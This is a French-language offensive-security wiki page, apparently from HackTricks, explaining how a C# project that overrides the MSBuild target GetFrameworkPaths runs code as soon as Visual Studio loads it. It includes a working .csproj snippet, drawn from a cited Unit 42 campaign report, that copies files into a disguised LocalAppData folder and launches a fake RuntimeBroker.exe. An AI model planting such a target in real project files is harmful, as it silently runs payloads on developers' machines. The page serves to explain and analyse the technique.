# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Exécution de MSBuild lors du chargement d’un projet Visual Studio

{{#include ../banners/hacktricks-training.md}}

Ouvrir un projet C# dans Visual Studio n’est pas une simple lecture passive. Sa compilation en temps de conception appelle des cibles MSBuild nommées pour initialiser IntelliSense, les références et le débogage **avant** que le développeur ne sélectionne Générer ou Exécuter. `GetFrameworkPaths` est l’une de ces cibles. Un projet qui redéfinit cette cible peut transformer le chargement du projet en exécution de code dans le contexte de l’utilisateur, sans qu’il soit nécessaire de cliquer sur une charge utile distincte.<sup>[[1]](#references)[[2]](#references)</sup>

Le projet décrit déclarait des fichiers de ressources, puis utilisait `MakeDir`, `Copy` et `Exec` dans sa cible de remplacement pour préparer et lancer une charge utile située dans le même répertoire. Cet extrait réduit reprend le chemin d’exécution présenté dans la figure 6 de la source ; il doit se trouver dans un fichier `.csproj`, et non dans un fichier XML autonome.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**L’ordre des imports est important :** MSBuild utilise la *dernière* définition d’une cible. Il n’est pas garanti qu’une cible écrite dans un fichier de projet remplace la cible Microsoft si un import ultérieur la redéfinit. Les projets de style SDK qui utilisent `<Project Sdk="...">` importent implicitement les cibles du SDK après le corps du projet ; il faut donc examiner l’ordre des imports évalué au lieu de supposer que cette surcharge exacte fonctionne dans tous les projets. `MSBuild.exe -preprocess:expanded.xml project.csproj` développe les imports sans compiler le projet et peut aider à localiser la définition effective de la cible.<sup>[[3]](#references)[[4]](#references)</sup>

Il s’agit d’une surface d’exécution de projet de développement, et non de l’installation d’une extension VSIX, et cela ne constitue pas en soi une élévation de privilèges. Si l’exécutable mis en place utilise un fichier `.exe.config` adjacent ou une DLL malveillants, poursuivez avec [le détournement d’AppDomainManager et le sideloading de DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Unit 42 - La campagne Blinder Tunnel cible les infrastructures irakiennes](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Intégration de Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Cibles MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Référence de la ligne de commande MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
